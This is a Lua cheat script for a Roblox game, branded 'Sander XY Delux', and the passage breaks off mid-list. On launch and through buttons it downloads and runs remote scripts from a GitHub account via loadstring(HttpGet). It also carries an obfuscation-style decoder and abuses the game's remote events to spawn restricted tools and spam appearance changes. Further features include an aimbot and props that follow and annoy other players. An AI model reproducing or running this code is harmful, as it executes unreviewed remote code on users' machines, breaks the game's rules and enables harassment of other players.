local players = game:GetService("Players")
local starterGui = game:GetService("StarterGui")
local workspaceService = game:GetService("Workspace")
local replicatedStorage = game:GetService("ReplicatedStorage")
local runService = game:GetService("RunService")
local virtualInputManager = game:GetService("VirtualInputManager")
local userInputService = game:GetService("UserInputService")
local tweenService = game:GetService("TweenService")
local coreGui = game:GetService("CoreGui")
local v1 = {}
local floor = math.floor
local random = math.random
local remove = table.remove
local char = string.char
local v2 = 0
local v3 = 2
local v4 = {}

for i = 1, 256 do
  v1[i] = i
end

repeat
  local v5 = remove(v1, (random(1, #v1)))
  v4[v5] = char(v5 - 1)
until #v1 == 0

local v6 = {}

local function getRemoved()
  if #v6 == 0 then
    v2 = (v2 * 21 + 4869235525851) % 35184372088832

    repeat
      v3 = v3 * 163 % 257
    until v3 ~= 1

    local v7 = v3 % 32
    local v8 = floor(v2 / 2 ^ (13 - (v3 - v7) / 32)) % 4294967296 / 2 ^ v7
    local v9 = floor(v8 % 1 * 4294967296) + floor(v8)
    local v10 = v9 % 65536
    local v11 = (v9 - v10) / 65536
    local v12 = v10 % 256
    local v13 = v11 % 256

    v6 = { v12, (v10 - v12) / 256, v13, (v11 - v13) / 256 }
  end

  return table.remove(v6)
end

local index = {}
local v14 = setmetatable({}, { __index = index, __metatable = nil })

local function f1(p1, key)
  if not index[key] then
    v6 = {}
    v2 = key % 35184372088832
    v3 = key % 255 + 2
    local length = string.len(p1)
    index[key] = ""
    local v15 = 152

    for j = 1, length do
      v15 = (string.byte(p1, j) + getRemoved() + v15) % 256
      index[key] = index[key] .. v4[v15 + 1]
    end
  end

  return key
end

pcall(function()
  loadstring(
    game:HttpGet("https://raw.githubusercontent.com/kigredns/testUIDK/refs/heads/main/discord.lua")
  )()
end)
task.wait(1)

args = { "RolePlayName", "「 😎 Sander XY Summer ☀️ 」" }
replicatedStorage.RE:FindFirstChild("1RPNam1eTex1t"):FireServer(unpack(args))
args = { [1] = "PickingRPNameColor", [2] = Color3.new(1, 1, 0) }
replicatedStorage.RE:FindFirstChild("1RPNam1eColo1r"):FireServer(unpack(args))
args = { "RolePlayBio", "Hello, " .. players.LocalPlayer.DisplayName }
replicatedStorage.RE:FindFirstChild("1RPNam1eTex1t"):FireServer(unpack(args))
args = { [1] = "PickingRPBioColor", [2] = Color3.new(0, 0, 0) }
replicatedStorage.RE:FindFirstChild("1RPNam1eColo1r"):FireServer(unpack(args))
loadstring(
  game:HttpGet("https://raw.githubusercontent.com/kigredns/testUIDK/refs/heads/main/SanderXYINTRO.lua")
)()
wait(2)
loadstring(
  game:HttpGet("https://raw.githubusercontent.com/kigredns/testUIDK/refs/heads/main/CloseDuplicateInfo.lua")
)()
local f2, waitForChild, waitForChild2, findFirstChild, f3, f4, findFirstChild2, instance,
      waitForChild3, getChildren, f5, f6, f7, findFirstChild3, findFirstChild4, f8, f9,
      fireServer, findFirstChild5, fireServer2, sanderXYdeluxui, findFirstChild6, value,
      connect, value2, connect2, value3, v16, applyEmmiter, v17, v18, value4, applyEmmiter2,
      v19, localPlayer, v20, list, localPlayer2, value5, v21, value6, v22, value7, localPlayer3,
      value8, v23, v24, cframe, v25, findFirstChild7, list2, localPlayer4, object, getPlayers,
      value9, v26, v27, v28, cframe2, v29, findFirstChild8, findFirstChild9, waitForChild4,
      localPlayer5, value10, getChildren2, instance2, f10, getChildren3, v30, v31, v32, v33,
      localPlayer6, value11, f11, findFirstChild10, v34, v35, v36, value12, v37, f12, remotes,
      value13, value14, value15, value16, value17, localPlayer7, v38, v39, v40, instance3, key2,
      f13, f14, v41, list3, listAddDropdown, value18, v42, v43, value19, fireServer3,
      localPlayer8, currentCamera, value20, live, findFirstChild11, v44, v45, connect3, f15,
      value21, value22, f16, v46, currentCamera2, localPlayer9, value23, value24, value25,
      list4, list5, list6, map, f17, players2, replicatedStorage2, localPlayer10, value26,
      invokeServer, f18, invokeServer2, getChildren4, localPlayer11, v47, f19, fireServer4, f20,
      players3

if game.placeId == 4924922222 then
  sanderXYdeluxui = loadstring(
    game:HttpGet("https://raw.githubusercontent.com/kigredns/testUIDK/refs/heads/main/SanderXYdeluxui.lua")
  )()
  local window = sanderXYdeluxui:MakeWindow({
    Name = "Title of the library",
    HidePremium = false,
    SaveConfig = true,
    IntroEnabled = false,
    ConfigFolder = "OrionTest",
  })

  Tab = window:MakeTab({
    Name = "「 Information 」",
    Icon = "rbxassetid://7734021680",
    PremiumOnly = false,
  })
  Tab:AddParagraph(
    "😎 Sander XY Delux ☀️", "Hi, I'm SanderDev and thank you for using my project."
  )
  Tab:AddParagraph(" Version! ", " ☀️ V2 Summer! ☀️")
  Tab:AddParagraph("Sander XY Update Changelog", "----------------------------")
  Tab:AddParagraph(
    "Added ",
    "+ Added Carnival Tab | + Added Balloon Aimbot | + Added Trails System | Trails for Local Player | Target Trails | Annoying Props | • Added Auto Hazard Lights | • Added Auto Head Lights | • Added Auto Suspension"
  )
  Tab:AddParagraph(
    "Information ",
    "Trails - Make props follow your character | Target Trails - Make props follow selected player | Annoying Props all - Props follow every player | WARNING: Do not use during Summer Carnival (only annoying props all)"
  )
  Tab:AddParagraph(
    "Teleports ",
    "+ Added House Teleport | Estate Teleport | Land Teleport | Motel Teleport | Apartment Teleport | Landmark Teleport"
  )
  Tab:AddParagraph(
    "Updated ",
    "+ Moved RP/Bio Name section to You tab | + Added Anti Sit | + Reworked Player List System | Auto updates | Better synchronization & performance"
  )
  Tab:AddParagraph(
    "Fixed ",
    "+ Fixed Loop Custom Body | + Fixed Bring Couch | + Fixed ESP | Player Skeleton | Player Name | Player Health | Red ESP | + Fixed Skin System | • Fixed Flip Vehicle | • Fixed Auto Wheel Texture"
  )
  Tab:AddParagraph(
    "Removed ",
    "- Removed Nazi Cat Logo | - Removed Aura from all items | - Removed Drawing Gun | - Removed outdated features"
  )
  Tab:AddParagraph(
    "Optimization ",
    "+ Added Script Loader Panel | + Updated loading screen design | + Optimized entire script for better performance"
  )
  Tab:AddButton({
    Name = "Roblox Account",
    Callback = function() setclipboard("https://www.roblox.com/pl/users/3016844381/profile") end,
  })
  Tab:AddButton({
    Name = "Roblox Group",
    Callback = function()
      setclipboard("https://www.roblox.com/pl/communities/35289663/Sander-X-Team#!/about")
    end,
  })
  Tab = window:MakeTab({
    Name = "「 Carnival 」",
    Icon = "rbxassetid://7734021680",
    PremiumOnly = false,
  })

  Players = players
  RunService = runService
  player = Players.LocalPlayer
  camera = workspace.CurrentCamera
  enabled = true
  smooth = 0.7
  target = nil

  function getBalloons()
    b = {}
    f = workspace:FindFirstChild("SummerCarnival")

    if f then
      f = f:FindFirstChild("Map")
    end

    if f then
      f = f:FindFirstChild("Attractions")
    end

    if f then
      f = f:FindFirstChild("BalloonPop")
    end

    if f then
      f = f:FindFirstChild("Balloons")
    end

    if not f then
      return b
    end

    for _, value27 in pairs(f:GetChildren()) do
      p = value27:IsA("Model")
          and (value27:FindFirstChild("PrimaryPart")
            or value27:FindFirstChild("HumanoidRootPart")
            or value27:FindFirstChildOfClass("BasePart"))
        or value27:IsA("BasePart") and value27

      if p and p.Parent then
        table.insert(b, { model = value27, part = p })
      end
    end

    return b
  end

  function getClosest()
    all = getBalloons()

    if #all == 0 then
      return nil
    end

    best = nil
    bestDist = math.huge
    pos = camera.CFrame.Position

    for _, value28 in pairs(all) do
      if value28.part and value28.part.Parent then
        dist = (value28.part.Position - pos).Magnitude

        if dist < bestDist then
          bestDist = dist
          best = value28
        end
      end
    end

    return best
  end

  function alive()
    c = player.Character

    if not c then
      return false
    end

    h = c:FindFirstChild("Humanoid")
    return h and h.Health > 0
  end

  function getBalloonCount()
    all = getBalloons()
    return #all
  end

  function switchTarget()
    target = getClosest()
  end

  function isAimbotActive()
    return enabled
  end

  RunService.RenderStepped:Connect(function()
    if not enabled or not alive() then
      return
    end

    if target and (not target.part or not target.part.Parent) then
      target = getClosest()
    end

    if not target then
      target = getClosest()
    end

    if target and target.part and target.part.Parent then
      camera.CFrame = camera.CFrame:Lerp(
        CFrame.new(camera.CFrame.Position, target.part.Position), smooth
      )
    end
  end)

  Tab:AddToggle({
    Name = "「 Balloon Aimbot 」",
    Default = nil,
    Callback = function(value29)
      enabled = value29

      if not value29 then
        target = nil
      end
    end,
  })
  Tab = window:MakeTab({
    Name = "「 You 」",
    Icon = "rbxassetid://7734021680",
    PremiumOnly = false,
  })
  Tab:AddSection({ Name = "「 RP/BIO Name 」" })
  Tab:AddDropdown({
    Name = "Custom Name:",
    Default = "",
    Options = {
      "HACKER", "SANDER XY THE BEST", "DARK WEB", "2026", "1x1x1x1", "OWNER",
      "BYE SANDER X FOREVER!",
    },
    Callback = function(value30)
      local findFirstChild12 = replicatedStorage:FindFirstChild("RE")
        :FindFirstChild("1RPNam1eTex1t")

      if not findFirstChild12 then
        return
      end

      local v48 = {
        HACKER = "҉H҉҉A҉҉C҉҉K҉҉E҉҉R҉",
        ["SANDER XY THE BEST"] = "҉S҉҉A҉҉N҉҉D҉҉E҉҉R҉ ҉X҉ ҉T҉҉H҉҉E҉ ҉B҉҉E҉҉S҉҉T҉",
        ["DARK WEB"] = "҉D҉҉A҉҉R҉҉K҉ ҉W҉҉E҉҉B҉",
        ["2026"] = "҉2҉҉0҉҉2҉҉6҉",
        ["1x1x1x1"] = "҉1҉҉x҉҉1҉҉x҉҉1҉҉x҉҉1҉",
        OWNER = "҉O҉҉W҉҉N҉҉E҉҉R҉",
        ["BYE SANDER X FOREVER!"] = "҉B҉҉Y҉҉E҉ ҉S҉҉A҉҉N҉҉D҉҉E҉҉R҉ ҉X҉ ҉F҉҉O҉҉R҉҉E҉҉V҉҉E҉҉R҉҉!҉",
      }

      if v48[value30] then
        args = { "RolePlayName", v48[value30] }
        findFirstChild12:FireServer(unpack(args))
      end
    end,
  })
  Tab:AddTextbox({
    Name = "RolePlay Name:",
    Default = "Here Write",
    TextDisappear = true,
    Callback = function(value31)
      args = { "RolePlayName", value31 }
      local findFirstChild13 = replicatedStorage.RE:FindFirstChild("1RPNam1eTex1t")

      if findFirstChild13 then
        findFirstChild13:FireServer(unpack(args))
        print(". " .. value31)
      end
    end,
  })
  Tab:AddTextbox({
    Name = "RolePlay Bio:",
    Default = "Here  Write",
    TextDisappear = true,
    Callback = function(value32)
      args = { "RolePlayBio", value32 }
      local findFirstChild14 = replicatedStorage.RE:FindFirstChild("1RPNam1eTex1t")

      if findFirstChild14 then
        findFirstChild14:FireServer(unpack(args))
        print(". " .. value32)
      end
    end,
  })

  findFirstChild6 = replicatedStorage.RE:FindFirstChild("1RPNam1eColo1r")
  value = false
  connect = nil
  value2 = false
  connect2 = nil

  Tab:AddToggle({
    Name = "RGB Name",
    Default = false,
    Callback = function(value33)
      value = value33
      local v49

      if value and not connect then
        v49 = 0
        connect = runService.Heartbeat:Connect(function(delta)
          if not value then
            return
          end

          v49 = (v49 + delta * 0.15) % 1
          findFirstChild6:FireServer("PickingRPNameColor", Color3.fromHSV(v49, 1, 1))
        end)
      elseif not value and connect then
        connect:Disconnect()
        connect = nil
      end
    end,
  })
  Tab:AddToggle({
    Name = "RGB Bio",
    Default = false,
    Callback = function(value34)
      value2 = value34
      local v50

      if value2 and not connect2 then
        v50 = 0
        connect2 = runService.Heartbeat:Connect(function(delta2)
          if not value2 then
            return
          end

          v50 = (v50 + delta2 * 0.15) % 1
          findFirstChild6:FireServer("PickingRPBioColor", Color3.fromHSV(v50, 1, 1))
        end)
      elseif not value2 and connect2 then
        connect2:Disconnect()
        connect2 = nil
      end
    end,
  })
  Tab:AddSection({ Name = "「 Body Function 」" })

  rainbowEnabled = false
  rainbowColors = {
    "Bright red", "Bright orange", "Bright yellow", "Bright green", "Bright blue",
    "Bright violet",
  }

  function changeColor(p2)
    replicatedStorage:WaitForChild("Remotes"):WaitForChild("ChangeBodyColor"):FireServer(p2)
  end

  task.spawn(function()
    while true do
      if rainbowEnabled then
        for _, value35 in ipairs(rainbowColors) do
          if not rainbowEnabled then
            break
          end

          changeColor(value35)
          task.wait(0.3)
        end
      end

      task.wait(0.3)
    end
  end)
  Tab:AddToggle({
    Name = "「 Loop Rainbow Skin 」",
    Default = false,
    Callback = function(value36) rainbowEnabled = value36 end,
  })
  value3 = false
  LoopConnection = nil
  v16 = false

  Tab:AddToggle({
    Name = "「 Loop Custom Body 」",
    Default = false,
    Callback = function(value37)
      value3 = value37

      if value37 then
        v16 = false

        if LoopConnection then
          LoopConnection = nil
        end

        LoopConnection = task.spawn(function()
          while value3 and not v16 do
            replicatedStorage:WaitForChild("Remotes")
              :WaitForChild("ChangeCharacterBody"):InvokeServer(unpack({
              { 86500008, 86500036, 86500054, 0, 0, 86498048 },
            }))
            replicatedStorage:WaitForChild("Remotes")
              :WaitForChild("ChangeCharacterBody"):InvokeServer(unpack({
              { 27112025, 27112039, 27112052, 27112068, 27112056, 0 },
            }))
            replicatedStorage:WaitForChild("Remotes")
              :WaitForChild("ChangeCharacterBody"):InvokeServer(unpack({
              { 4637244207, 4637242874, 4637116155, 4637243648, 4637242166, 4637245706 },
            }))
            replicatedStorage:WaitForChild("Remotes")
              :WaitForChild("ChangeCharacterBody"):InvokeServer(
              unpack({ { 0, 0, 0, 0, 0, 0 } })
            )
            replicatedStorage:WaitForChild("Remotes")
              :WaitForChild("ChangeCharacterBody"):InvokeServer(unpack({
              { 376532000, 376531012, 376530220, 376531703, 376531300, 0 },
            }))
            replicatedStorage:WaitForChild("Remotes")
              :WaitForChild("ChangeCharacterBody"):InvokeServer(unpack({
              { 86500008, 86500036, 86500054, 86500078, 86500064, 86498048 },
            }))
            replicatedStorage:WaitForChild("Remotes")
              :WaitForChild("ChangeCharacterBody"):InvokeServer(
              unpack({ { 0, 0, 0, 0, 0, 0 } })
            )
            replicatedStorage:WaitForChild("Remotes")
              :WaitForChild("ChangeCharacterBody"):InvokeServer(unpack({
              { 86500008, 86500036, 86500054, 86500078, 86500064, 86498048 },
            }))
            replicatedStorage:WaitForChild("Remotes")
              :WaitForChild("ChangeCharacterBody"):InvokeServer(unpack({
              { 86499666, 86499698, 86499716, 376547092, 376546668, 86498113 },
            }))
            replicatedStorage:WaitForChild("Remotes")
              :WaitForChild("ChangeCharacterBody"):InvokeServer(unpack({
              { 86499666, 86499698, 86499716, 86499793, 86499753, 86498113 },
            }))
            replicatedStorage:WaitForChild("Remotes")
              :WaitForChild("ChangeCharacterBody"):InvokeServer(unpack({
              { 86499666, 86499698, 86499716, 4637243648, 4637242166, 86498113 },
            }))
            replicatedStorage:WaitForChild("Remotes")
              :WaitForChild("ChangeCharacterBody"):InvokeServer(unpack({
              { 86499666, 86499698, 86499716, 4637122096, 4637120072, 86498113 },
            }))
            replicatedStorage:WaitForChild("Remotes")
              :WaitForChild("ChangeCharacterBody"):InvokeServer(unpack({
              { 86499666, 86499698, 86499716, 86500078, 86500064, 86498113 },
            }))
            replicatedStorage:WaitForChild("Remotes")
              :WaitForChild("ChangeCharacterBody"):InvokeServer(unpack({
              { 4637151279, 4637120775, 4637119437, 4637122096, 4637120072, 86498113 },
            }))
            replicatedStorage:WaitForChild("Remotes")
              :WaitForChild("ChangeCharacterBody"):InvokeServer(unpack({
              { 376547767, 376547341, 376547633, 376547092, 376546668, 86498113 },
            }))
            replicatedStorage:WaitForChild("Remotes")
              :WaitForChild("ChangeCharacterBody"):InvokeServer(unpack({
              { 48474356, 1, 0, 0, 0, 0 },
            }))

            task.wait(0.5)
          end
        end)
      else
        v16 = true

        if LoopConnection then
          LoopConnection = nil
        end

        replicatedStorage:WaitForChild("Remotes")
          :WaitForChild("ResetCharacterAppearance"):FireServer()
      end
    end,
  })
  Tab:AddSection({ Name = "「 Fire Effects (NO GAMEPASS!) 」" })

  applyEmmiter = replicatedStorage.Remotes.ApplyEmmiter
  v17 = { "Fire White", "Fire Orange", "Fire Green", "Fire Blue", "Fire Purple", "Fire Black" }
  v18 = {
    ["Fire White"] = { "1", "030FireWhite" },
    ["Fire Orange"] = { "2", "031FireOrange" },
    ["Fire Green"] = { "3", "032FireGreen" },
    ["Fire Blue"] = { "4", "033FireBlue" },
    ["Fire Purple"] = { "5", "034FirePurple" },
    ["Fire Black"] = { "6", "035FireBlack" },
  }
  value4 = false
  Tab:AddToggle({
    Name = "「 Loop Fire Effects 」",
    Default = false,
    Callback = function(value38)
      value4 = value38

      if value38 then
        spawn(function()
          local count = 1

          while value4 do
            local v51 = v18[v17[count]]

            if v51 then
              local v52, v53 = unpack(v51)
              applyEmmiter:InvokeServer(v52, v53)
            end

            count = count + 1

            if count > #v17 then
              count = 1
            end

            wait(0.2)
          end
        end)
      end
    end,
  })
  applyEmmiter2 = replicatedStorage.Remotes.ApplyEmmiter
  v19 = {
    ["Fire White"] = { "1", "030FireWhite" },
    ["Fire Orange"] = { "2", "031FireOrange" },
    ["Fire Green"] = { "3", "032FireGreen" },
    ["Fire Blue"] = { "4", "033FireBlue" },
    ["Fire Purple"] = { "5", "034FirePurple" },
    ["Fire Black"] = { "6", "035FireBlack" },
  }

  Tab:AddDropdown({
    Name = "「 Select Fire Effect 」",
    Default = nil,
    Options = {
      "Fire White", "Fire Orange", "Fire Green", "Fire Blue", "Fire Purple", "Fire Black",
    },
    Callback = function(value39)
      local v54 = v19[value39]

      if v54 then
        local v55, v56 = unpack(v54)
        applyEmmiter2:InvokeServer(v55, v56)
      end
    end,
  })
  Tab:AddSection({ Name = "「 Functions of need 」" })

  localPlayer = players.LocalPlayer
  local v57 = game
  local getService = v57.GetService

  function f2(p3)
    if p3 and typeof(p3) == "RBXScriptConnection" then
      p3:Disconnect()
    end
  end

  v20 = getService(v57, "RunService")
  list = {}

  Tab:AddToggle({
    Name = "「 Anti Sit 」",
    Default = false,
    Callback = function(value40)
      local function connect4(waitForChild5)
        if not waitForChild5 then
          return
        end

        pcall(function() waitForChild5:SetStateEnabled(Enum.HumanoidStateType.Seated, false) end)
        local connect5 = waitForChild5.StateChanged:Connect(function(_, p4)
          if p4 == Enum.HumanoidStateType.Seated then
            waitForChild5:ChangeState(Enum.HumanoidStateType.GettingUp)
          end
        end)

        if connect5 then
          table.insert(list, connect5)
        end
      end

      local function connect6()
        local function waitForChild6(p5)
          local waitForChild7 = p5:WaitForChild("Humanoid", 5)

          if waitForChild7 then
            connect4(waitForChild7)
          end
        end

        local connect7 = localPlayer.CharacterAdded:Connect(waitForChild6)

        if connect7 then
          table.insert(list, connect7)
        end

        if localPlayer.Character then
          waitForChild6(localPlayer.Character)
        end
      end

      local function f21()
        for _, value41 in ipairs(list) do
          f2(value41)
        end

        table.clear(list)
        local humanoid = localPlayer.Character
          and localPlayer.Character:FindFirstChildOfClass("Humanoid")

        if humanoid then
          pcall(function() humanoid:SetStateEnabled(Enum.HumanoidStateType.Seated, true) end)
        end
      end

      if value40 then
        connect6()
        local connect8 = v20.Heartbeat:Connect(function()
          local humanoid2 = localPlayer.Character
            and localPlayer.Character:FindFirstChildOfClass("Humanoid")

          if humanoid2 then
            pcall(function() humanoid2:SetStateEnabled(Enum.HumanoidStateType.Seated, false) end)
          end
        end)

        if connect8 then
          table.insert(list, connect8)
        end
      else
        f21()
      end
    end,
  })
  Tab:AddButton({
    Name = "Free Cam By Wojtes_BMW",
    Callback = function()
      loadstring(
        game:HttpGet("https://raw.githubusercontent.com/kigredns/testUIDK/refs/heads/main/FreeCamBySanderDev.lua")
      )()
    end,
  })
  Tab:AddSection({ Name = "「 Radioactive 」" })
  Tab:AddButton({
    Name = "Radioactive Avatar",
    Callback = function()
      local localPlayer12 = players.LocalPlayer

      if not localPlayer12 then
        return
      end

      local findFirstChild15 = workspace:FindFirstChild("001_Lots")

      if not findFirstChild15 then
        return
      end

      local humanoidRootPart = localPlayer12.Character
        and localPlayer12.Character:FindFirstChild("HumanoidRootPart")

      if not humanoidRootPart then
        return
      end

      local function f22(title, text, p6)
        task.wait(0.5)
        pcall(function()
          starterGui:SetCore("SendNotification", {
            Title = title,
            Text = text,
            Duration = 3,
            Icon = p6 or "",
          })
        end)
      end

      local function findFirstChild16(instance4)
        local housePickedByPlayer = instance4:FindFirstChild("HousePickedByPlayer") or instance4
        local components = (housePickedByPlayer:FindFirstChild("HouseModel")
          or housePickedByPlayer):FindFirstChild("Components")

        if not components then
          return false
        end

        local water = components:FindFirstChild("Water")

        if not water then
          return false
        end

        if (water:FindFirstChildWhichIsA("TouchTransmitter")
            or water:FindFirstChildWhichIsA("TouchInterest"))
          and typeof(firetouchinterest) == "function" then
          firetouchinterest(humanoidRootPart, water, 0)
          task.wait(0.1)
          firetouchinterest(humanoidRootPart, water, 1)
        else
          local cframe3 = humanoidRootPart.CFrame
          humanoidRootPart.CFrame = water.CFrame + Vector3.new(0, 5, 0)
          task.wait(0.15)
          humanoidRootPart.CFrame = cframe3
        end

        return true
      end

      for _, value42 in ipairs(findFirstChild15:GetChildren()) do
        if value42.Name:lower():find("house") then
          if findFirstChild16(value42) then
            f22(
              "XY Team", "Your Character Started Radioactived!", "rbxassetid://130069738634749"
            )
            return
          end
        end
      end

      for _, value43 in ipairs(findFirstChild15:GetChildren()) do
        if not value43.Name:lower():find("house") then
          if findFirstChild16(value43) then
            f22(
              "XY Team", "Your Character Started Radioactived!", "rbxassetid://130069738634749"
            )
            return
          end
        end
      end
    end,
  })

  localPlayer2 = players.LocalPlayer

  if not localPlayer2 then
    return
  end

  value5 = false
  v21 = false

  Tab:AddToggle({
    Name = "「 Loop Radioactive Avatar 」",
    Default = false,
    Callback = function(value44)
      if not v21 then
        v21 = true
        value5 = value44
        return
      end

      value5 = value44

      if value44 then
        starterGui:SetCore("SendNotification", {
          Title = "XY Team",
          Text = "You have enabled the Loop Radioactive Avatar.",
          Duration = 3,
          Icon = "rbxassetid://130069738634749",
        })
        task.spawn(function()
          local function findFirstChild17(instance5, humanoidRootPart2)
            local housePickedByPlayer2 = instance5:FindFirstChild("HousePickedByPlayer")
              or instance5
            local components2 = (housePickedByPlayer2:FindFirstChild("HouseModel")
              or housePickedByPlayer2):FindFirstChild("Components")

            if not components2 then
              return false
            end

            local water2 = components2:FindFirstChild("Water")

            if not water2 then
              return false
            end

            if (water2:FindFirstChildWhichIsA("TouchTransmitter")
                or water2:FindFirstChildWhichIsA("TouchInterest"))
              and typeof(firetouchinterest) == "function" then
              firetouchinterest(humanoidRootPart2, water2, 0)
              task.wait(0.1)
              firetouchinterest(humanoidRootPart2, water2, 1)
            else
              local cframe4 = humanoidRootPart2.CFrame
              humanoidRootPart2.CFrame = water2.CFrame + Vector3.new(0, 5, 0)
              task.wait(0.15)
              humanoidRootPart2.CFrame = cframe4
            end

            return true
          end

          while value5 do
            local findFirstChild18 = workspace:FindFirstChild("001_Lots")
            local humanoidRootPart3 = localPlayer2.Character
              and localPlayer2.Character:FindFirstChild("HumanoidRootPart")

            if findFirstChild18 and humanoidRootPart3 then
              local flag = false

              for _, value45 in ipairs(findFirstChild18:GetChildren()) do
                if value45.Name:lower():find("house")
                  and findFirstChild17(value45, humanoidRootPart3) then
                  flag = true
                  break
                end
              end

              if not flag then
                for _, value46 in ipairs(findFirstChild18:GetChildren()) do
                  if not value46.Name:lower():find("house")
                    and findFirstChild17(value46, humanoidRootPart3) then
                    break
                  end
                end
              end
            end

            task.wait(30)
          end
        end)
      else
        starterGui:SetCore("SendNotification", {
          Title = "XY Team",
          Text = "You have disabled the Loop Radioactive Avatar.",
          Duration = 3,
          Icon = "rbxassetid://130069738634749",
        })
      end
    end,
  })
  Tab:AddSection({ Name = "「 Smoke 」" })
  Tab:AddButton({
    Name = "Smoke Avatar",
    Callback = function()
      local localPlayer13 = players.LocalPlayer
      local humanoidRootPart4 = (localPlayer13.Character
        or localPlayer13.CharacterAdded:Wait()):WaitForChild("HumanoidRootPart")
      local catchFire = workspace:FindFirstChild("Mall")
        and workspace.Mall:FindFirstChild("Pizza")
        and workspace.Mall.Pizza:FindFirstChild("PizzaOven")
        and workspace.Mall.Pizza.PizzaOven:FindFirstChild("CatchFire")

      if not catchFire then
        return
      end

      firetouchinterest(humanoidRootPart4, catchFire, 0)
      task.wait(0.1)
      firetouchinterest(humanoidRootPart4, catchFire, 1)
      starterGui:SetCore("SendNotification", {
        Title = "XY Team",
        Text = "Your Character Started Smoking!",
        Duration = 3,
        Icon = "rbxassetid://130069738634749",
      })
    end,
  })

  value6 = false
  v22 = false

  Tab:AddToggle({
    Name = "「 Loop Smoke Avatar 」",
    Default = false,
    Callback = function(value47)
      if not v22 then
        v22 = true
        return
      end

      value6 = value47

      if value47 then
        starterGui:SetCore("SendNotification", {
          Title = "XY Team",
          Text = "You have enabled the Loop Smoke Avatar.",
          Duration = 3,
          Icon = "rbxassetid://130069738634749",
        })
        task.spawn(function()
          while value6 do
            local localPlayer14 = players.LocalPlayer
            local humanoidRootPart5 = (localPlayer14.Character
              or localPlayer14.CharacterAdded:Wait()):WaitForChild("HumanoidRootPart")
            local catchFire2 = workspace:FindFirstChild("Mall")
              and workspace.Mall:FindFirstChild("Pizza")
              and workspace.Mall.Pizza:FindFirstChild("PizzaOven")
              and workspace.Mall.Pizza.PizzaOven:FindFirstChild("CatchFire")

            if catchFire2 then
              firetouchinterest(humanoidRootPart5, catchFire2, 0)
              task.wait(0.1)
              firetouchinterest(humanoidRootPart5, catchFire2, 1)
            end

            task.wait(1)
          end
        end)
      else
        starterGui:SetCore("SendNotification", {
          Title = "XY Team",
          Text = "You have disabled the Loop Smoke Avatar.",
          Duration = 3,
          Icon = "rbxassetid://130069738634749",
        })
      end
    end,
  })
  Tab = window:MakeTab({
    Name = "「 Fun 」",
    Icon = "rbxassetid://7734021680",
    PremiumOnly = false,
  })
  Tab:AddSection({ Name = "「 Help 」" })
  Tab:AddButton({
    Name = "Equip ALL",
    Callback = function()
      LocalPlayer = players.LocalPlayer

      function equipAllTools()
        backpack = LocalPlayer.Backpack
        character = LocalPlayer.Character

        for _, value48 in pairs(backpack:GetChildren()) do
          if value48:IsA("Tool") then
            value48.Parent = character
          end
        end
      end

      equipAllTools()
    end,
  })
  Tab:AddButton({
    Name = "Restart Items",
    Callback = function()
      local localPlayer15 = players.LocalPlayer
      local v58 = localPlayer15.Character or localPlayer15.CharacterAdded:Wait()
      v58:WaitForChild("Humanoid").Health = 0
    end,
  })
  Tab:AddSection({ Name = "「 Secret items 」" })
  Tab:AddButton({
    Name = "Get Chainsaw",
    Callback = function()
      local localPlayer16 = players.LocalPlayer
      replicatedStorage:WaitForChild("RE"):WaitForChild("1Playe1rTrigge1rEven1t"):FireServer(
        unpack(
        {
        "ToolGiveToServer", localPlayer16, "Chainsaw",
      }
      )
      )
    end,
  })
  Tab:AddButton({
    Name = "Get MoneyGun",
    Callback = function()
      local localPlayer17 = players.LocalPlayer
      replicatedStorage:WaitForChild("RE"):WaitForChild("1Playe1rTrigge1rEven1t"):FireServer(
        unpack(
        {
        "ToolGiveToServer", localPlayer17, "MoneyGun",
      }
      )
      )
    end,
  })
  Tab:AddButton({
    Name = "Get Cannon",
    Callback = function()
      local localPlayer18 = players.LocalPlayer
      replicatedStorage:WaitForChild("RE"):WaitForChild("1Playe1rTrigge1rEven1t"):FireServer(
        unpack(
        {
        "ToolGiveToServer", localPlayer18, "Cannon",
      }
      )
      )
    end,
  })
  Tab:AddButton({
    Name = "Get Nuclear Barrel",
    Callback = function()
      local localPlayer19 = players.LocalPlayer
      replicatedStorage:WaitForChild("RE"):WaitForChild("1Playe1rTrigge1rEven1t"):FireServer(
        unpack(
        {
        "ToolGiveToServer", localPlayer19, "NuclearBarrel",
      }
      )
      )
    end,
  })
  Tab:AddButton({
    Name = "Get Crystals",
    Callback = function()
      args = { "PickingTools", "Crystals" }
      replicatedStorage:WaitForChild("RE"):WaitForChild("1Too1l"):InvokeServer(unpack(args))
    end,
  })
  Tab:AddButton({
    Name = "Get Snow Cannon",
    Callback = function()
      local localPlayer20 = players.LocalPlayer
      replicatedStorage:WaitForChild("RE"):WaitForChild("1Playe1rTrigge1rEven1t"):FireServer(
        unpack(
        {
        "ToolGiveToServer", localPlayer20, "SnowballCannon",
      }
      )
      )
    end,
  })
  Tab:AddSection({ Name = "「 For Buildings 」" })

  value7 = false
  Tab:AddToggle({
    Name = "「 Spin 」",
    Default = false,
    Callback = function(value49) value7 = value49 end,
  })
  runService.RenderStepped:Connect(function()
    if value7 then
      local localPlayer21 = players.LocalPlayer
      local humanoidRootPart6 = (localPlayer21.Character
        or localPlayer21.CharacterAdded:Wait()):FindFirstChild("HumanoidRootPart")

      if humanoidRootPart6 then
        humanoidRootPart6.CFrame = humanoidRootPart6.CFrame * CFrame.Angles(0, math.rad(35), 0)
      end
    end
  end)

  Tab:AddSection({ Name = "「 Drop Function 」" })
  Tab:AddButton({
    Name = "Get All Items (U NEED THIS)",
    Callback = function()
      args = { "ClearAllTools" }
      replicatedStorage:WaitForChild("RE"):WaitForChild("1Clea1rTool1s"):FireServer(
        unpack(args)
      )
      local localPlayer22 = players.LocalPlayer
      local v59 = localPlayer22.Character or localPlayer22.CharacterAdded:Wait()
      local currentCamera3 = workspace.CurrentCamera
      local list7 = {
        "Bloxaide", "Coke", "BottledWater", "Milk", "Mocha", "ShakeChocolate", "FrapStrawberry",
        "FrapMint", "Icecream", "Hershey", "Reeses", "CottonCandyPurple", "CakePink", "Donut",
        "CookieChip", "YummyBread", "MuffinBlueBerry", "Pizza", "Pretzel", "Waffle", "Guda",
        "Burrito", "HotDog", "Chips", "Popcorn", "Sandwich", "Taco", "Hamburger", "AppleGreen",
        "BreakfestPlate1", "BurgerTray", "DinnerPlate3", "DinnerPlate1", "Banana", "Apple",
        "DinnerPlate2", "LunchPlate1", "PrisonTray", "TakeOutPizza", "TakeOutHappyBurger",
